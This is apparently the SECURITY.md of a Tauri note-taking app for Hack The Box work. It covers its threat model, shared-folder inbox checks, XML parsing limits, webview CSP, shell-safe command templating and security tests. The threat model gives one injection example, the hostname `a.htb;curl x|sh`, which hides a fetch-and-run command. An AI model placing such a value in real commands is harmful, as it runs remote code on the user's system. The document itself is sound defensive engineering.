# Security

What the app defends against, how, and which file does it. Read the section you're changing before you touch a parser, the inbox, templating, export or the webview's settings.

## Threat model

The attack VM (Parrot or Kali) talks to hostile networks: HTB targets, and other players on shared VPN labs who can reach your tun0 IP. Assume the VM **may be compromised**, and treat **everything that originates there as untrusted**. That includes scan output (attacker-controlled banners, hostnames, HTTP titles), pasted text and inbox files.

Assets to protect: the Windows host, the vault's integrity, and the app's IPC (a script running in the webview could call backend commands).

Primary risks:
1. Bridge abuse: the VM writes malicious files into the host (path traversal, symlinks, oversized files, executables).
2. Parser attacks: XXE, entity expansion ("billion laughs"), deeply nested XML.
3. Stored XSS: banner or markdown content executes script in the webview and then calls IPC.
4. Command injection via templating: a malicious hostname such as `a.htb;curl x|sh` gets substituted into a command you paste into your terminal.
5. Terminal/clipboard tricks: ANSI escape sequences, bidi/zero-width Unicode hiding what a command really does.
6. Supply chain: compromised npm or cargo dependencies.
7. Data exposure: loot and writeups leaking through sync or git. HTB rules also forbid publishing writeups for active machines.

## Shared-folder inbox

- **Dedicated inbox only.** Share a single empty folder (e.g. `E:\HTB-Inbox`). Never share the vault, a drive or your user profile.
- **VM mount options (Parrot and Kali):** mount only the inbox at `/mnt/htb-inbox` with `noexec,nosuid,nodev`. Don't use VirtualBox auto-mount, which mounts under `/media/sf_*` with default options. Disable drag-and-drop.
  - VirtualBox: `sudo mount -t vboxsf -o noexec,nosuid,nodev,uid=$(id -u),gid=$(id -g) htb-inbox /mnt/htb-inbox`
  - VMware: `sudo vmhgfs-fuse .host:/htb-inbox /mnt/htb-inbox -o noexec,nosuid,nodev,allow_other`
  - Parrot ships with AppArmor enabled. Optionally confine tools that write to the inbox, and keep it out of firejail-whitelisted home paths.
- **Clipboard:** bidirectional is needed for the copy/paste workflow, but only the user's explicit actions move data. The app never reads the clipboard on its own.
- **Ingest pipeline (`src-tauri/src/inbox.rs`):**
  1. The app lists the folder every few seconds while its window is visible, once an inbox has been set.
  2. Reject symlinks, junctions, other reparse points, folders, and names with a `:` (alternate data streams).
  3. Accept a bare file name only, checked by the same name rules as the vault (`validate_component`), so a path can't leave the inbox.
  4. Allowlist extensions (`.xml .nmap .gnmap .txt .log`), and cap the size at 20 MB. Files from other tools come in through the same steps as evidence ([evidence](features.md#tool-output-as-evidence)).
  5. Open without following reparse points (`FILE_FLAG_OPEN_REPARSE_POINT`), re-check the open handle, and read the file **once into memory** (size-capped, UTF-8 only). The previewed snapshot is exactly what gets imported, so the VM can't swap the file between preview and import.
  6. Parse and validate, then show an import preview the user must confirm before anything enters the vault.
  7. Delete the inbox file after a successful import.
  8. The inbox must not contain or sit inside the vault, and can't be a drive root.
- The app **never executes, opens with a shell or previews as HTML** anything from the inbox.

## Parsing

- XML via `quick-xml` with **no DTDs, no entities and no external resolution**. The only DOCTYPE accepted is the bare `<!DOCTYPE nmaprun>` that nmap writes at the top of its `-oX` files, once, before the root element. It declares nothing. Any other DOCTYPE is refused: another name, an internal subset (`[...]`), or a `SYSTEM` or `PUBLIC` identifier. Nesting depth and element count are capped.
- Every parsed field is validated: IPs parse as `IpAddr`, ports as `u16`, hostnames must match strict DNS label rules, and banners are stored as inert text.
- Parsers are fuzzed with `cargo fuzz` ([security testing](#security-testing)).
- **Output from other tools is not parsed** ([evidence](features.md#tool-output-as-evidence)). It's stored as evidence: cleaned of escape and control characters, then fenced. The threat model is unchanged:
  - a fence longer than any backtick run means the output can't end its code block, so it can't add headings, links or markup to the note (property test and the `evidence` fuzz target)
  - it's rendered as code like any pasted output, so stored XSS (risk 3) is no worse than it is today
  - the only values taken out of it are hostnames from DNS-record lines, which pass `validate::hostname` (the same rule as typed hosts) and are added only after you tick them, so a hostile zone can't put a `;` or a space into the `/etc/hosts` command (risk 4)
  - the extractor is small, line-based and has no nesting, and it's covered by a property test and the same fuzz target

## Webview hardening

- **Strict CSP:** `default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'none'; connect-src ipc: http://ipc.localhost; img-src 'self' data:; font-src 'self' data:`. No `unsafe-eval`, no `unsafe-inline` scripts, no remote origins.
  - `style-src` allows `'unsafe-inline'`, because CodeMirror injects its styles at runtime and the Svelte UI uses inline style attributes. Script injection stays blocked.
  - Don't set `frame-src`. Tauri adds the isolation iframe's per-launch origin (`isolation-<uuid>.localhost`) itself, and an explicit `frame-src` blocks it. Found by testing.
- **Markdown is never turned into HTML.** Notes are shown by CodeMirror as styled text, so HTML and images in a note stay source text. A lint test bans `{@html}`, `innerHTML` and similar sinks.
- **Links:** URLs in notes can't be opened from the app. The only pages it opens are the built-in references (`references.rs`), by id, in the system browser.
- **Untrusted text** (banners, pasted output) is rendered as escaped text or in code blocks only, never interpreted.
- **Tauri capabilities:** least privilege. No `shell` plugin, no generic `fs` plugin exposed to JS. Only the app's own narrow commands are available, each validating its inputs (paths are vault-relative IDs, resolved and checked in Rust).
- The Tauri **isolation pattern** is on, so IPC messages pass through a sandboxed validator.
- Devtools disabled in release builds. No remote content is ever loaded.

## Safe command templating

- Values from validated fields (IP, hostnames, port) go in as they are. Any other value goes in unquoted only if every character is shell-safe; otherwise it's **single-quoted**, and the panel says which variables were quoted. The full rules are in [command variables](features.md#command-variables).
- Raw insertion requires an explicit `{{!VAR}}`, written by the playbook's author.
- Copying a command strips control characters, bidi overrides and zero-width characters. Pasted text loses its escape sequences and control characters. Names and saved commands containing bidi or zero-width characters are refused, and the editor draws any that are left in a note visibly.

## Data at rest

- Loot is HTB-only data, stored as plain text.
- A new vault's `.gitignore` excludes `.index/` and `loot.md`.
- [Writeup export](features.md#writeup-export) works only for boxes marked retired, and never includes loot.
- Keep the vault out of cloud-sync folders, or encrypt it if it is synced, and don't store `.ovpn` files or real personal credentials in it.

## Supply chain

- Keep dependencies minimal. Commit lockfiles and run `npm ci`.
- There is no auto-updater. If one is added, it must be Tauri's signed updater.
- Review updates: Dependabot opens weekly PRs for Cargo, npm and GitHub Actions, and CI checks each one.

## Security testing

| Kind | What runs | Where |
|---|---|---|
| SCA (dependencies) | `cargo deny` with `src-tauri/deny.toml`: advisories, crates.io-only sources, licence allowlist. `npm audit` (moderate and above fail). | CI on every push and weekly |
| SAST (code) | CodeQL (`security-and-quality`) for Rust and TypeScript; clippy with `-D warnings`; a lint test that fails on `{@html}`, `innerHTML`, `eval` and similar sinks | CI |
| Secrets | gitleaks over the whole history (`.gitleaks.toml` allowlists only the fake test fixtures; `.gitleaksignore` pins two false positives by fingerprint) | CI |
| Property tests | Redaction never leaks a loot value or private key; untrusted values render as exactly one shell word; accepted names are safe and resolved paths stay in the vault; parsers of untrusted text never panic; frontmatter round-trips | `cargo test` |
| Fuzzing (in place of DAST) | `cargo-fuzz` targets for nmap output, frontmatter, loot.md, code fences, playbooks and wikilinks, redaction, and tool output stored as evidence | CI: 2 min per target per push, 30 min weekly |
| IPC boundary | The capability grants only the app's commands; isolation and a strict CSP stay on; the isolation hook, actually run, refuses plugin, core and unknown commands | `cargo test`, `npm test` |

- **Why not DAST:** classic DAST scans a running web service, and this app has none. The webview's IPC is only reachable from inside the app. The real attack surface is untrusted content (scan files from the VM, pasted output, notes), so fuzzing and property tests cover it instead.
- **Each property was checked against a deliberately broken implementation** (no quote escaping, `:` allowed in names, fixed-length fences, no loot redaction) to prove it fails when it should.
- **Fuzzing found two real bugs, both in frontmatter round-trips:**
  - List items containing `"` were written as `"a\"b"` but read back as broken lists.
  - The text `'null'` was written back as a plain `null`, which reads as an empty value. CI's fuzz job found this one.
  - Both are fixed, with regression tests and a round-trip property.
- **Refused calls never settle:** a command the isolation hook refuses is dropped before it reaches Rust, so the call never resolves (it doesn't reject either).
- **CodeQL on a private repository:** code scanning uploads need a public repository or GitHub Code Security, so while the repository is private the job keeps the results, prints them and fails on any warning or error. Once it's public, results go to the Security tab.
- **Branch protection:** `.github/rulesets/main.json` protects `main` (no deletion or force-push; changes arrive by pull request with every CI and CodeQL check green; repository admins can bypass). Rulesets need a public repository or GitHub Pro, so apply it when the repository goes public: `gh api -X POST repos/zachbil5/HTB-Notepad/rulesets --input .github/rulesets/main.json`.

## VM hygiene

Take VM snapshots (Parrot or Kali) before each box, use a host-only network plus the VPN, and keep the VM firewalled from LAN services on the host.

## Where each control lives

| Control | File |
|---|---|
| File and folder name rules | `src-tauri/src/validate.rs` (`validate_component`) |
| Path validation, link refusal | `src-tauri/src/vault/path.rs` (tests in `vault/tests.rs`) |
| Atomic writes | `src-tauri/src/vault/atomic.rs` |
| Deleting by moving to `.trash/` (no link following) | `src-tauri/src/vault/trash.rs` |
| Which notes and folders the tree may delete | `src-tauri/src/entries.rs` |
| Adding a service by hand (cleaning, refusing duplicates) | `src-tauri/src/services.rs` (`add`), notes written in `boxes/services.rs`; the pick list in `src/lib/core/services.ts` |
| Promoting retrospective lessons (only the box's own, never twice, insert-only) | `src-tauri/src/playbook/promote.rs`, lessons read in `boxes/retro.rs` |
| IPC surface | `src-tauri/src/commands/` (one file per feature; shared state and the write lock in `commands/state.rs`) |
| Per-command permissions | `src-tauri/build.rs` + `src-tauri/capabilities/main.json` |
| Isolation hook (command allowlist) | `isolation/index.js` |
| nmap parsing (DTD refusal, depth and size caps) | `src-tauri/src/scan/xml.rs`, `scan/plain.rs` |
| Scan field cleaning | `src-tauri/src/scan/model.rs` |
| Inbox (no link following, snapshot read) | `src-tauri/src/inbox.rs` |
| Paste and banner cleaning (escape codes, controls, bidi/zero-width) | `src-tauri/src/text.rs` |
| Code fences that pasted output can't break out of | `src-tauri/src/markdown.rs` |
| Other tool output as evidence; hostnames from DNS records | `src-tauri/src/evidence.rs`, `evidence/note.rs`, `evidence/dns.rs` |
| Shell-safe templating | `src-tauri/src/template.rs` |
| Hint ladder gating (unrevealed hints never leave Rust) | `src-tauri/src/playbook/guide.rs`; counts in `playbook/progress.rs` |
| Reference URL allowlist | `src-tauri/src/references.rs` |
| Search index (parameterised SQL, neutralised FTS queries, loot kept out) | `src-tauri/src/index/store.rs`, `index/query.rs` |
| Loot cleaning and flag validation | `src-tauri/src/loot/model.rs` |
| Writeup export (retired-only guard) | `src-tauri/src/export.rs` |
| Writeup redaction and secret warnings | `src-tauri/src/export/redact.rs` |
| CSP | `src-tauri/tauri.conf.json` |

To add a command, follow the list in [AGENTS.md](../AGENTS.md#adding-or-renaming-an-ipc-command).

## Not built

Earlier versions of the design described these as if they existed. They don't, so don't rely on them:

- Rejecting hard links in the inbox
- Waiting for an inbox file's size to settle before listing it. A half-written file is read as it is, but you see the preview before importing.
- Warning when a vault holds `.ovpn` files or personal credentials
- Encrypting `loot.md` with Windows DPAPI
- Signing release builds
